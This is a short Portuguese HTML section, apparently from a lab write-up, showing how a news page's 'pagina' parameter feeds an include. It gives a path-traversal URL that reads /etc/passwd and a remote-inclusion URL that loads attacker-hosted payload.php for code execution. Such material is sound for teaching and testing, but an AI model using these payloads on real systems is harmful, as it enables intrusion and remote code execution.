<section>
    <h2>Abuso do carregamento remoto</h2>
    <p>O botão Ampliar notícia envia o valor direto para o include.</p>
    <pre>http://localhost:8080/modal.php?pagina=../../../../etc/passwd</pre>
    <p>Habilite um servidor http simples e injete código php remoto:</p>
    <pre>http://localhost:8080/modal.php?pagina=http://seu_ip/payload.php</pre>
    <p>O php será interpretado integralmente, liberando execução local.</p>
</section>